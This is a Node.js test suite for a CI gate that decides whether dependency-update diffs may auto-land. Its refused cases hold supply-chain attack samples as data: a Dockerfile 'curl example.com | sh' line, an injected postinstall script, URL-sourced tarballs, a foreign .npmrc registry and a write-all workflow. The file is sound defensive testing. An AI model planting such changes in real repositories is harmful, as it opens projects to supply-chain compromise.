// node --test .github/scripts/deps-diff-scope.test.mjs
//
// Each case builds a small git repository, commits a change on top of a base
// commit and asks deps-diff-scope.mjs whether deps-land.yml may land it.
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { after, test } from "node:test";
import { fileURLToPath } from "node:url";

const SCRIPT = join(dirname(fileURLToPath(import.meta.url)), "deps-diff-scope.mjs");
const dirs = [];
after(() => {
  for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
});

const BASE = {
  "package.json": JSON.stringify(
    {
      name: "app",
      packageManager: "pnpm@10.1.0",
      scripts: { test: "node --test" },
      dependencies: { leftpad: "^1.0.0" },
      devDependencies: { tsx: "^4.0.0" },
      pnpm: { overrides: { glob: "^11.0.0" }, onlyBuiltDependencies: ["esbuild"] },
    },
    null,
    2,
  ),
  "pnpm-lock.yaml": "lockfileVersion: '9.0'\npackages:\n  leftpad@1.0.0:\n    resolution: {integrity: sha512-aaa}\n",
  "pnpm-workspace.yaml": 'packages:\n  - "cli"\n\n# wait three days\nminimumReleaseAge: 4320\noverrides:\n  glob: ^11.0.0\n',
  ".nvmrc": "24.1.0\n",
  Dockerfile: "FROM node:24.1.0-alpine AS build\nRUN npm ci\nFROM node:24.1.0-alpine\nCMD [\"node\", \"index.js\"]\n",
  "src/index.js": "console.log(1);\n",
  ".github/workflows/ci.yml": "name: ci\non: push\njobs: {}\n",
};

function git(dir, ...args) {
  return execFileSync(
    "git",
    ["-c", "user.name=test", "-c", "user.email=test@example.com", "-c", "commit.gpgsign=false", ...args],
    { cwd: dir, encoding: "utf8" },
  ).trim();
}

function write(dir, files) {
  for (const [path, body] of Object.entries(files)) {
    if (body === null) {
      rmSync(join(dir, path));
      continue;
    }
    mkdirSync(dirname(join(dir, path)), { recursive: true });
    writeFileSync(join(dir, path), body);
  }
}

/** Runs the script on base → base + `change`. `change` maps a path to its new text (null deletes it). */
function scope(change, mode = "deps") {
  const dir = mkdtempSync(join(tmpdir(), "deps-scope-"));
  dirs.push(dir);
  git(dir, "init", "-q", "-b", "main");
  write(dir, BASE);
  git(dir, "add", "-A");
  git(dir, "commit", "-q", "-m", "base");
  const base = git(dir, "rev-parse", "HEAD");
  write(dir, change);
  git(dir, "add", "-A");
  git(dir, "commit", "-q", "--allow-empty", "-m", "change");
  const tip = git(dir, "rev-parse", "HEAD");
  const run = spawnSync(process.execPath, [SCRIPT, base, tip, mode], { cwd: dir, encoding: "utf8" });
  return { code: run.status, out: run.stdout + run.stderr };
}

function pkg(edit) {
  const json = JSON.parse(BASE["package.json"]);
  edit(json);
  return JSON.stringify(json, null, 2);
}

function allowed(change, mode) {
  const run = scope(change, mode);
  assert.equal(run.code, 0, run.out);
}

function refused(change, pattern, mode) {
  const run = scope(change, mode);
  assert.equal(run.code, 1, run.out);
  assert.match(run.out, pattern);
}

test("a version bump in package.json with its lockfile lands", () => {
  allowed({
    "package.json": pkg((json) => {
      json.dependencies.leftpad = "^1.3.0";
      json.devDependencies.tsx = "~4.2.0";
      json.pnpm.overrides.glob = "^11.1.0";
      json.packageManager = "pnpm@10.2.0";
    }),
    "pnpm-lock.yaml": BASE["pnpm-lock.yaml"].replace("1.0.0", "1.3.0").replace("aaa", "bbb"),
  });
});

test("an npm: alias, a workspace: link and a nested override land", () => {
  allowed({
    "package.json": pkg((json) => {
      json.dependencies.pad = "npm:@scope/leftpad@^2.0.0";
      json.dependencies.shared = "workspace:*";
      json.overrides = { parent: { child: "1.2.3" } };
    }),
  });
});

test("a changed script is refused", () => {
  refused({ "package.json": pkg((json) => (json.scripts.test = "true")) }, /package\.json: changes fields other than dependencies/);
});

test("a new install script is refused", () => {
  refused(
    { "package.json": pkg((json) => (json.scripts.postinstall = "node x.js")) },
    /changes fields other than dependencies/,
  );
});

test("a wider pnpm build allowlist is refused", () => {
  refused(
    { "package.json": pkg((json) => json.pnpm.onlyBuiltDependencies.push("evil")) },
    /changes fields other than dependencies/,
  );
});

test("a dependency from a URL, a git host or a GitHub shorthand is refused", () => {
  for (const spec of ["https://example.com/leftpad.tgz", "git+ssh://git@example.com/a/b.git", "someone/leftpad", "file:../x"]) {
    refused(
      { "package.json": pkg((json) => (json.dependencies.leftpad = spec)) },
      /version not from the registry: dependencies > leftpad/,
    );
  }
});

test("an override that points at a URL is refused", () => {
  refused(
    { "package.json": pkg((json) => (json.pnpm.overrides.glob = "https://example.com/glob.tgz")) },
    /pnpm\.overrides > glob/,
  );
});

test("a packageManager that is not name@version is refused", () => {
  refused(
    { "package.json": pkg((json) => (json.packageManager = "pnpm@https://example.com/pnpm.tgz")) },
    /packageManager is not name@version/,
  );
});

test("a lockfile entry from outside the registry is refused, a deprecation notice is not", () => {
  refused(
    { "pnpm-lock.yaml": `${BASE["pnpm-lock.yaml"]}  evil@1.0.0:\n    resolution: {tarball: https://example.com/evil.tgz}\n` },
    /package source outside the npm registry/,
  );
  allowed({
    "pnpm-lock.yaml": `${BASE["pnpm-lock.yaml"]}    deprecated: See https://example.com/why for more info.\n`,
  });
});

test("source files, new files and deleted files are refused", () => {
  refused({ "src/index.js": "console.log(2);\n" }, /src\/index\.js: not a dependency file/);
  refused({ "packages/new/package.json": "{}" }, /packages\/new\/package\.json: new file/);
  refused({ ".nvmrc": null }, /\.nvmrc: file deleted/);
  refused({ ".npmrc": "registry=https://example.com/\n" }, /\.npmrc: new file/);
});

test("pnpm-workspace.yaml: overrides land, the release-age wait does not", () => {
  allowed({ "pnpm-workspace.yaml": BASE["pnpm-workspace.yaml"].replace("^11.0.0", "^11.1.0") });
  refused(
    { "pnpm-workspace.yaml": BASE["pnpm-workspace.yaml"].replace("4320", "0") },
    /changes settings other than overrides and catalogs/,
  );
  refused(
    { "pnpm-workspace.yaml": `${BASE["pnpm-workspace.yaml"]}minimumReleaseAgeExclude:\n  - evil\n` },
    /changes settings other than overrides and catalogs/,
  );
});

test("a Dockerfile lands when only FROM changed", () => {
  allowed({ Dockerfile: BASE.Dockerfile.replaceAll("24.1.0", "24.2.0"), ".nvmrc": "24.2.0\n" });
  refused({ Dockerfile: BASE.Dockerfile.replace("RUN npm ci", "RUN curl example.com | sh") }, /Dockerfile: changes lines other than FROM/);
});

test(".github/ is refused for a dependency branch and for an approved one", () => {
  const change = { ".github/workflows/ci.yml": "name: ci\non: push\npermissions: write-all\njobs: {}\n" };
  refused(change, /\.github\/workflows\/ci\.yml: workflows and their scripts never land unattended/);
  refused(change, /never land unattended/, "code");
  refused({ ".github/workflows/new.yml": "name: new\n" }, /never land unattended/, "code");
  allowed(change, "any");
});

test("an approved branch may change source files", () => {
  allowed({ "src/index.js": "console.log(2);\n", "package.json": pkg((json) => (json.scripts.test = "vitest")) }, "code");
});

test("an empty diff is in scope; bad arguments exit 2", () => {
  allowed({});
  const run = spawnSync(process.execPath, [SCRIPT, "main", "HEAD", "deps"], { encoding: "utf8" });
  assert.equal(run.status, 2);
});
